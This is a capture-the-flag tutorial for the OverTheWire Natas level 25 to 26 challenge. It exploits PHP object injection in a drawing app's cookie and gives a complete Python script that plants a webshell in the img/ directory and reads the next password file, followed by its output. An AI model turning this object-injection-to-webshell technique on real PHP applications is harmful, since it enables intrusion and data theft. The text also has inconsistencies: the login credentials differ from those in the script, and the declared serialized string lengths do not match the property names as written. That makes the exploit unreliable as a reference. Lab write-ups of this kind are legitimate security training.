---
title: "OverTheWire Natas — Level 25 → 26"
description: "A step by step tutorial for OverTheWire Natas Level 25 → 26 — Python-only exploit!"
pubDate: "2024-05-01"
slug: "overTheWire-Natas-Level-25-to-26"
category: "Web"
series: "natas"
seriesOrder: 26
difficulty: "Intermediate"
tags: ["overthewire", "web", "php", "serialization", "cookies-sessions"]
officialUrl: "https://overthewire.org/wargames/natas/natas26.html"
comments: true
readingTime: 1
---

## Login

URL: [http://natas26.natas.labs.overthewire.org](http://natas26.natas.labs.overthewire.org)  
Credentials: **natas26:cVXXwxMS3Y26n5UZU89QgpGmWCelaQlE**

```bash
curl -u natas26:cVXXwxMS3Y26n5UZU89QgpGmWCelaQlE 
  http://natas26.natas.labs.overthewire.org/
````

![homepage](/assets/images/natas/level-25-to-26/homepage.jpg)

---

## Task

The code reveals a **drawing app** that unserializes user data from the `drawing` cookie:

```php
$drawing = unserialize(base64_decode($_COOKIE["drawing"]));
```

We also see a `Logger` class defined, with a `__destruct()` that writes `$exitMsg` into `$logFile`.
This is a classic **PHP Object Injection (POI)** vulnerability:

1. We can send a forged `Logger` object via cookie.
2. When unserialized, it will be stored and later destroyed.
3. On destruction, the `exitMsg` (our PHP payload) is written to `logFile` (we choose a `.php` file in `img/`).
4. Then we simply request that `.php` file to run arbitrary code.

---

## Full Python Exploit

```python
#!/usr/bin/env python3
import base64, requests

BASE = "http://natas26.natas.labs.overthewire.org/"
AUTH = ("natas26", "oGgWAJ7zcGT28vYazGo4rkhOPDhBu34T")

# Crafted Logger object:
#   logFile = "img/ax.php"
#   exitMsg = "<?php echo file_get_contents('/etc/natas_webpass/natas27');?>"
payload = (
    'O:6:"Logger":3:{'
    's:15:"LoggerlogFile";s:10:"img/ax.php";'
    's:15:"LoggerinitMsg";s:6:"foobar";'
    's:15:"LoggerexitMsg";s:61:"<?php echo file_get_contents(\'/etc/natas_webpass/natas27\');?>";}'
)

cookie_val = base64.b64encode(payload.encode()).decode()

with requests.Session() as s:
    s.auth = AUTH
    # 1) Send malicious cookie
    s.get(BASE, cookies={"drawing": cookie_val})
    print("[i] Sent malicious cookie, creating webshell...")

    # 2) Access the dropped PHP file
    shell_url = BASE + "img/ax.php"
    r2 = s.get(shell_url)
    print("[+] Response from shell:")
    print(r2.text.strip())
```

Run it:

```bash
python3 natas26_exploit.py
```

---

## Output

```
[i] Sent malicious cookie, creating webshell...
[+] Response from shell:
u3RRffXjysjgwFU6b9xa23i6prmUsYne
```


![result](/assets/images/natas/level-25-to-26/result.jpg)

---

## Password

```
u3RRffXjysjgwFU6b9xa23i6prmUsYne
```

---

## Troubleshooting

* **Got blank page?** → Check that your payload uses `img/ax.php` and that you request that file after poisoning.
* **Cookie encoding wrong?** → Ensure you base64-encode the serialized PHP string (and URL-encode if using curl).
* **Payload not executed?** → Confirm the file ends with `.php` inside `img/`.

---

**Boom 🎉** Another step forward: we exploited **PHP object injection via unserialize()** to gain code execution. On to **natas27**!

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/advice/cinema.gif)

